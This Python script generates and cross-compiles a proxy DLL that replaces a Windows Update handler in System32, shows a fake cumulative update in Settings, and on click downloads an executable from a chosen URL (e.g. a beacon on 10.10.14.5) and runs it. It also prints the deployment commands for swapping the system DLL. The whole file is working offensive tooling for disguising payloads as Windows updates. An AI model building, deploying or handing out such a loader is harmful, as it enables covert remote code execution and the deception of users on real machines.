#!/usr/bin/env python3
"""
wugen — generator for FakeWindowsUpdateInjector proxy DLL.

Bakes YOUR payload URL / save location / fake update text into mu_proxy_main.c
and cross-compiles it to MusUpdateHandlers.dll.

Examples:
  # download your payload from an HTTP server, then run it
  ./wugen.py --url http://10.10.14.5:8000/beacon.exe

  # run an EXISTING payload already on the target (no download)
  ./wugen.py --path "C:\\Tools\\beacon.exe"

  # custom display text
  ./wugen.py --url https://files.example.com/upd.exe \
             --path "C:\\ProgramData\\Microsoft\\wuext\\upd.exe" \
             --title "2025-11 Cumulative Update for Windows 11 (KB5049912)" \
             --status "Installing updates..." \
             --delay 3000 -o MusUpdateHandlers.dll

Deploy on target (admin):
  copy C:\\Windows\\System32\\MusUpdateHandlers.dll C:\\Windows\\System32\\MusUpdateHandlers_real.dll
  copy MusUpdateHandlers.dll C:\\Windows\\System32\\MusUpdateHandlers.dll
  start ms-settings:windowsupdate
"""

from __future__ import annotations

import argparse
import os
import re
import shutil
import subprocess
import sys
import tempfile

HERE = os.path.dirname(os.path.abspath(__file__))
# Sairento-Step vendored copy: source/def live next to this file.
DEFAULT_REPO = HERE
if os.environ.get("SAIRENTO_MINGW_ROOT"):
    MINGW_ROOT = os.environ["SAIRENTO_MINGW_ROOT"]
elif os.path.isdir("/tmp/opencode"):
    MINGW_ROOT = "/tmp/opencode/mingw/root"
else:
    MINGW_ROOT = os.path.join(tempfile.gettempdir(), "sairento-mingw")

DEF_TITLE = "2099-13 Update to infect your computer (KB6969420)"
DEF_STATUS = "Your PC is being hacked right now"
DEF_DELAY = 6000

BOOTSTRAP_DEBS = [
    "gcc-mingw-w64-base",
    "gcc-mingw-w64-x86-64-win32",
    "gcc-mingw-w64-x86-64-win32-runtime",
    "gcc-mingw-w64-x86-64-posix",
    "gcc-mingw-w64-x86-64-posix-runtime",
    "binutils-mingw-w64-base",
    "binutils-mingw-w64-x86-64",
    "mingw-w64-x86-64-dev",
    "mingw-w64-common",
]


def c_wstr(s: str) -> str:
    """Render a python string as a C wide-string literal (with L prefix)."""
    out = []
    for ch in s:
        if ch == "\\":
            out.append("\\\\")
        elif ch == '"':
            out.append('\\"')
        elif ord(ch) < 128:
            out.append(ch)
        else:
            out.append("\\u%04x" % ord(ch))
    return 'L"' + "".join(out) + '"'


def sub1(pattern: str, repl: str, text: str, what: str) -> str:
    new, n = re.subn(pattern, repl, text, count=1)
    if n == 0:
        sys.exit(f"error: could not patch {what} (source layout changed?)")
    return new


def find_gcc(cli: str | None) -> str | None:
    candidates = []
    if cli:
        candidates.append(cli)
    env = os.environ.get("WUGEN_GCC")
    if env:
        candidates.append(env)
    w = shutil.which("x86_64-w64-mingw32-gcc")
    if w:
        candidates.append(w)
    candidates.append(os.path.join(MINGW_ROOT, "usr/bin/x86_64-w64-mingw32-gcc"))
    for c in candidates:
        if c and os.path.isfile(c) and os.access(c, os.X_OK):
            return c
    return None


def bootstrap_gcc() -> str | None:
    """Download + extract mingw packages without root (Debian/Ubuntu)."""
    if shutil.which("apt-get") is None:
        return None
    print("[*] mingw not found — bootstrapping toolchain (no root needed)...")
    debs_dir = os.path.join(MINGW_ROOT, "debs")
    root = MINGW_ROOT
    os.makedirs(debs_dir, exist_ok=True)
    subprocess.run(["apt-get", "download", *BOOTSTRAP_DEBS], cwd=debs_dir,
                   check=True, stdout=subprocess.DEVNULL)
    for d in os.listdir(debs_dir):
        if d.endswith(".deb"):
            subprocess.run(["dpkg", "-x", os.path.join(debs_dir, d), root], check=True)
    bindir = os.path.join(root, "usr/bin")
    gcc = os.path.join(bindir, "x86_64-w64-mingw32-gcc")
    if not os.path.exists(gcc):
        os.symlink("x86_64-w64-mingw32-gcc-win32", gcc)
    return gcc if os.path.exists(gcc) else None


def main() -> int:
    ap = argparse.ArgumentParser(
        description="Generate a FakeWindowsUpdateInjector MusUpdateHandlers.dll "
                    "with your payload URL and display strings.",
        formatter_class=argparse.ArgumentDefaultsHelpFormatter,
    )
    ap.add_argument("--url", default=None,
                    help="payload download URL, e.g. http://10.10.14.5:8000/beacon.exe. "
                         "Omit to run an EXISTING payload on the target (local mode, "
                         "requires --path)")
    ap.add_argument("--path", default=None,
                    help="payload location on the target. Required in local mode "
                         "(no --url). Default in download mode: C:\\WUPoc\\update_payload.exe")
    ap.add_argument("--title", default=DEF_TITLE,
                    help="fake update title shown in Settings")
    ap.add_argument("--status", default=DEF_STATUS,
                    help="fake status description text")
    ap.add_argument("--delay", type=int, default=DEF_DELAY,
                    help="ms before the entry accepts a click")
    ap.add_argument("-o", "--out", default="MusUpdateHandlers.dll",
                    help="output DLL path")
    ap.add_argument("--src", default=os.path.join(DEFAULT_REPO, "mu_proxy_main.c"),
                    help="path to mu_proxy_main.c")
    ap.add_argument("--def", dest="deffile",
                    default=os.path.join(DEFAULT_REPO, "mu_proxy_main.def"),
                    help="path to mu_proxy_main.def")
    ap.add_argument("--gcc", default=None, help="path to x86_64-w64-mingw32-gcc")
    ap.add_argument("--keep", action="store_true", help="keep patched source next to output")
    args = ap.parse_args()

    local_mode = args.url is None
    if local_mode and not args.path:
        ap.error("--path is required in local mode (no --url): "
                 "point it at the existing payload on the target")
    path = args.path or r"C:\WUPoc\update_payload.exe"

    if not os.path.isfile(args.src):
        sys.exit(f"error: source not found: {args.src}")
    with open(args.src, encoding="utf-8") as f:
        src = f.read()

    # --- patch payload save path (both modes) ---
    src = sub1(r'(LPCWSTR path\s*=\s*)L"[^"]*"',
               lambda m: m.group(1) + c_wstr(path), src, "payload path")

    if local_mode:
        # --- strip the download call: run the existing file directly ---
        src = sub1(r'HRESULT hr = pDownload\(NULL, url, path, 0, NULL\);\s*'
                   r'if\s*\(hr != 0\)\s*\{\s*return 1;\s*\}',
                   '(void)url; /* local mode: payload already exists on disk */',
                   src, "download block")
    else:
        # --- patch payload URL ---
        src = sub1(r'(LPCWSTR url\s*=\s*)L"[^"]*"',
                   lambda m: m.group(1) + c_wstr(args.url), src, "payload URL")

    # --- patch display strings (CreateStringPV literal + length) ---
    def patch_str(text: str, old: str, new: str) -> str:
        pat = re.compile(r'CreateStringPV\(L"' + re.escape(old) + r'",\s*\d+\)')
        repl = "CreateStringPV(" + c_wstr(new) + ", %d)" % len(new)
        out, n = pat.subn(repl, text, count=1)
        if n == 0:
            print(f"warning: default string not found, skipping: {old!r}")
        return out

    src = patch_str(src, DEF_TITLE, args.title)
    src = patch_str(src, DEF_STATUS, args.status)

    # --- patch click delay ---
    src = sub1(r'Sleep\(6000\)', f"Sleep({args.delay})", src, "click delay")

    # --- build ---
    gcc = find_gcc(args.gcc) or bootstrap_gcc()
    if not gcc:
        sys.exit("error: no x86_64-w64-mingw32-gcc found. "
                 "Install gcc-mingw-w64-x86-64 or pass --gcc.")

    build_dir = os.path.dirname(os.path.abspath(args.out)) or "."
    os.makedirs(build_dir, exist_ok=True)
    patched_src = os.path.join(build_dir, "mu_proxy_main_patched.c")
    with open(patched_src, "w", encoding="utf-8") as f:
        f.write(src)

    cmd = [gcc, "-shared", "-o", os.path.abspath(args.out),
           patched_src, args.deffile, "-lole32", "-loleaut32", "-O2"]
    r = subprocess.run(cmd, capture_output=True, text=True)
    if r.returncode != 0:
        print(r.stdout + r.stderr)
        sys.exit("error: build failed")

    # --- verify baked-in strings survived into the DLL (UTF-16LE) ---
    with open(args.out, "rb") as f:
        blob = f.read()
    checks = []
    if args.url:
        checks.append(("url", args.url))
    checks += [("title", args.title), ("status", args.status)]
    for label, s in checks:
        if s.encode("utf-16-le") not in blob:
            print(f"warning: {label} string not found in DLL bytes")
    if args.keep:
        keep_path = os.path.splitext(args.out)[0] + ".c"
        shutil.copy(patched_src, keep_path)
        print(f"[*] patched source: {keep_path}")
    os.remove(patched_src)

    size = os.path.getsize(args.out)
    print(f"[+] built {os.path.abspath(args.out)} ({size} bytes)")
    if local_mode:
        print(f"    payload : {path}  (existing file on target, no download)")
    else:
        print(f"    payload : {args.url}")
        print(f"    saved to: {path}")
    print(f"    title   : {args.title}")
    print(f"    status  : {args.status}")
    print(f"    delay   : {args.delay} ms")
    print()
    print("Deploy (admin) on target:")
    print(r"  copy C:\Windows\System32\MusUpdateHandlers.dll C:\Windows\System32\MusUpdateHandlers_real.dll")
    print(r"  copy MusUpdateHandlers.dll C:\Windows\System32\MusUpdateHandlers.dll")
    print(r"  start ms-settings:windowsupdate")
    return 0


if __name__ == "__main__":
    sys.exit(main())